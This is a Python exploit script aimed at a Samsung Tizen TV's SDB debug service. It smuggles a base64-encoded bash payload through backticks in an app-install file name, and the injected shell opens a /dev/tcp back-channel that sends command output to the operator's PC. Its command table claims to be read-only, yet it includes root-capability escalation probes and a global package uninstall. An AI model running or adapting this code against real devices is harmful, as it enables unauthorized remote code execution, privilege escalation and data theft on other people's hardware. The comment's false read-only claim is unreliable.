import os, socket, base64, secrets, threading, json
from pathlib import Path
from sdb_read import send,recv,stream,HOST

HOST_PC=os.environ['HOST_PC_IP']
# Fixed read-only inventory. No app installation, removal or firmware writes.
COMMANDS={
 'mixer':'amixer -c 0 contents',
 'services':'systemctl show org.tizen.acr-service-app org.tizen.multi-assistant-service hbbtv-service com.samsung.tv.nfc-monitor -p Id -p ActiveState -p MainPID',
 'appflags':'''sqlite3 -readonly /opt/dbspace/.pkgmgr_parser.db 'select app_id,app_disable,package from package_app_info;' ''',
 'registry':"which sqlite3;ls -l /opt/dbspace/.pkgmgr_parser.db;sqlite3 /opt/dbspace/.pkgmgr_parser.db '.schema package_app_info'",
 'recordhelp':'arecord -l;which pactl;ls -l /run/user/5001/pulse /opt/usr/home/owner/.config/pulse',
 'remove-promotion':'pkgcmd -u -n yL49PNFmjW --global',
 'audiotools':'which arecord parec ffmpeg amixer tinycap curl openssl python node;ls /usr/bin/*alsa* /usr/bin/*audio*',
 'pcmstate':'cat /proc/asound/card0/pcm5c/sub0/status;cat /proc/asound/card0/pcm6c/sub0/status;cat /proc/asound/card0/pcm7c/sub0/status',
 'pkgall':'pkgcmd -l --global',
 'pkghelp':'pkgcmd --help;wascmd --help',
 'ownerpkgs':'pkgcmd -l --uid 5001',
 'uidprobe':"/usr/sbin/capsh --caps='cap_setuid,cap_setgid+eip' --uid=0 -- -c id",
 'nsprobe':"/usr/sbin/capsh --caps='cap_setgid,cap_sys_admin+eip' -- -c 'id;unshare -m /bin/true'",
 'caps':'getcap /usr/sbin/capsh /bin/bash /usr/sbin/sdbd-tarlauncher; /usr/sbin/capsh --print',
 'packages':'pkgcmd -l',
 'build':'cat /etc/*release*;cat /etc/*info*',
 'identity':'id;cat /etc/info.ini;cat /etc/version;uname -a',
 'resources':'df -k;free;ps',
 'audio':'ls -l /dev/snd;cat /proc/asound/cards;cat /proc/asound/pcm',
 'rootpaths':'ls -l /usr/sbin/capsh /usr/sbin/sdbd-tarlauncher /usr/bin/dotnet*;cat /proc/self/status',
}

def probe(label,command):
 token=secrets.token_hex(8)
 with socket.socket() as listener:
  listener.bind((HOST_PC,0));listener.listen(1);listener.settimeout(12)
  port=listener.getsockname()[1]
  wrapped=f"exec 3<>/dev/tcp/{HOST_PC}/{port};echo {token} >&3;{{ {command};}} >&3 2>&3;exec 3>&-"
  script=f'/bin/mkdir /tmp/s-{token} 2>/dev/null&&{{ {wrapped};}}'
  encoded=base64.b64encode(script.encode()).decode()
  name='shell:0 appinstall tpk new2.tpk`printf${IFS}%s${IFS}'+encoded+'|base64${IFS}-d|bash`.tpk'
  if len(name.encode())>516:raise ValueError('Argument too long')
  errors=[]
  def launch():
   try:
    with socket.create_connection((HOST,26101),5) as s:
     s.settimeout(15);send(s,'CNXN',0x00100000,0x00040000,b'host::\0')
     if recv(s)[0]!='CNXN':raise RuntimeError('Handshake failed')
     stream(s,'capability:',1);stream(s,name,2)
   except Exception as e:errors.append(str(e))
  worker=threading.Thread(target=launch,daemon=True);worker.start()
  conn,peer=listener.accept()
  with conn:
   if peer[0]!=HOST:raise RuntimeError('Unexpected peer')
   conn.settimeout(8);data=b''
   while len(data)<1048576:
    chunk=conn.recv(16384)
    if not chunk:break
    data+=chunk
  worker.join(2)
  text=data.decode(errors='replace')
  if text.splitlines()[0]!=token:raise RuntimeError('Token mismatch')
  text='\n'.join(text.splitlines()[1:])
  Path('work/probe-'+label+'.txt').write_text(text)
  print(label+':\n'+text)
  if errors:print('Transport:',errors)

if __name__=='__main__':
 import sys
 key=sys.argv[1];probe(key,COMMANDS[key])
